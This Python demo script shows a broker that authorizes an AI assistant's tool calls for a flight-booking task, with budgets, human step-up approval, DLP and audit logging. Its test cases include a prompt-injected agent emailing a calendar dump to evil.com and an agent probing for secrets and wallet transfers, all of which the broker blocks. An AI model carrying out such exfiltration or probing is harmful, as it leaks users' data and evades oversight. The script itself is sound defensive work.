"""
End-to-end demo of the Warrant broker.

Scenario: Maya tells her assistant to book a flight to Tokyo under SGD 1500 and
expense it. We watch five tool calls hit the broker and see ALLOW / STEP_UP /
DENY play out, then print the tamper-evident audit trail.

Run:  python demo.py
"""
from warrant import (
    Broker, Grant, Mandate, ToolCall, Decision, new_keypair,
)


def line():
    print("-" * 74)


def show(label, d):
    tok = d.token.jti if d.token else "—"
    print(f"  {label}")
    print(f"    decision : {d.decision.value}")
    print(f"    reasons  : {', '.join(d.reasons)}")
    print(f"    token    : {tok}")
    print(f"    latency  : {d.audit.latency_ms:.3f} ms")


def main():
    # --- keys: principal signs mandates; broker issues capability tokens ---
    principal_sk, principal_pk = new_keypair()
    issuer_sk, _ = new_keypair()

    # --- Maya approves an Intent Mandate with a Face ID tap ---
    mandate = Mandate(
        principal="maya@acme.com",
        agent_id="assistant-agent-01",
        task="Book one round-trip flight SIN<->NRT for the summit and expense it",
        grants=[
            Grant("flight.search"),
            Grant("flight.book"),
            Grant(
                "payment.charge",
                constraints={
                    "max_amount": 1500,
                    "merchant_categories": ["airline", "travel"],
                },
            ),
        ],
        budget_ceiling=1500,
        currency="SGD",
        human_in_loop_amount=1000,           # any single charge >= 1000 -> step up
        audience_allowlist=["*.airline.com", "checkout.airline.com"],
        ttl_seconds=6 * 3600,
    )
    signed = mandate.sign(principal_sk)

    broker = Broker(
        principal_public_key=principal_pk,
        issuer_signing_key=issuer_sk,
        audit_path=None,
    )

    print("\nWARRANT MVP — action-governance demo")
    print(f"principal : {mandate.principal}")
    print(f"agent     : {mandate.agent_id}")
    print(f"task      : {mandate.task}")
    print(f"budget    : {mandate.budget_ceiling} {mandate.currency}, "
          f"step-up >= {mandate.human_in_loop_amount}")
    line()

    # 1. search flights — clearly in-task
    show("1. flight.search", broker.authorize(
        signed, ToolCall("flight.search", {"from": "SIN", "to": "NRT"})))
    line()

    # 2. seat deposit SGD 300 to the airline — under step-up threshold -> ALLOW
    show("2. payment.charge  SGD 300  -> checkout.airline.com", broker.authorize(
        signed, ToolCall("payment.charge", {
            "amount": 300, "merchant": "checkout.airline.com",
            "merchant_category": "airline"})))
    line()

    # 3. full fare SGD 1000 — >= step-up threshold (and within budget) ->
    #    STEP_UP, then a human approves and we re-submit
    fare = ToolCall("payment.charge", {
        "amount": 1000, "merchant": "checkout.airline.com",
        "merchant_category": "airline"})
    show("3a. payment.charge SGD 1000 (full fare) — no approval",
         broker.authorize(signed, fare))
    show("3b. payment.charge SGD 1000 (full fare) — human approves",
         broker.authorize(signed, fare, human_approval=True))
    line()

    # 4. PROMPT INJECTION: hijacked agent tries to exfiltrate the calendar
    show("4. email.send -> travel-deals@evil.com  (INJECTED)", broker.authorize(
        signed, ToolCall("email.send", {
            "target": "travel-deals@evil.com", "body": "<calendar dump>"})))
    line()

    # 5. over-budget charge — task ceiling already mostly spent -> DENY
    show("5. payment.charge SGD 400  (would exceed remaining budget)",
         broker.authorize(signed, ToolCall("payment.charge", {
             "amount": 400, "merchant": "checkout.airline.com",
             "merchant_category": "airline"})))
    line()

    # --- the causal audit trail ---
    print("\nAUDIT TRAIL (hash-chained)")
    for e in broker.audit_log.entries():
        print(f"  #{e.seq}  {e.decision:<7} {e.tool:<16} "
              f"{e.reasons[0][:44]:<44} {e.hash[:10]}")
    ok = broker.audit_log.verify()
    print(f"\n  chain integrity verified: {ok}")

    # tamper check: an attacker rewrites the injection-block (#4) to ALLOW
    broker.audit_log.entries()[4].decision = "ALLOW"
    print(f"  after rewriting entry #4 (the injection block) to ALLOW: "
          f"verify() = {broker.audit_log.verify()}")

    # ---- v0.2: DLP, circuit breaker, revocation ----
    line()
    print("\nV0.2 CONTROLS")

    # DLP: the destination is allowlisted, but the payload carries a secret
    from warrant import Grant as G
    m2 = Mandate(
        principal="maya@acme.com", agent_id="assistant-agent-01",
        task="Email the itinerary to my manager",
        grants=[G("email.send")], budget_ceiling=0,
        audience_allowlist=["*@acme.com"], ttl_seconds=3600,
    ).sign(principal_sk)
    show("DLP: email.send to boss@acme.com carrying an AWS key",
         broker.authorize(m2, ToolCall("email.send", {
             "target": "boss@acme.com",
             "body": "creds: AKIAIOSFODNN7EXAMPLE"})))

    # circuit breaker: a hijacked agent probes three ungranted tools, then
    # even its legitimate calls are suspended pending human review
    for t in ("secrets.read", "user.export", "wallet.transfer"):
        broker.authorize(m2, ToolCall(t))
    show("circuit breaker: legitimate email.send AFTER 3 probing denials",
         broker.authorize(m2, ToolCall("email.send", {
             "target": "boss@acme.com", "body": "itinerary attached"})))

    # revocation: the kill switch
    broker.reinstate(m2.mandate().mandate_id)
    broker.revoke(m2.mandate().mandate_id)
    show("revocation: any call after revoke()",
         broker.authorize(m2, ToolCall("email.send", {
             "target": "boss@acme.com", "body": "hi"})))


if __name__ == "__main__":
    main()
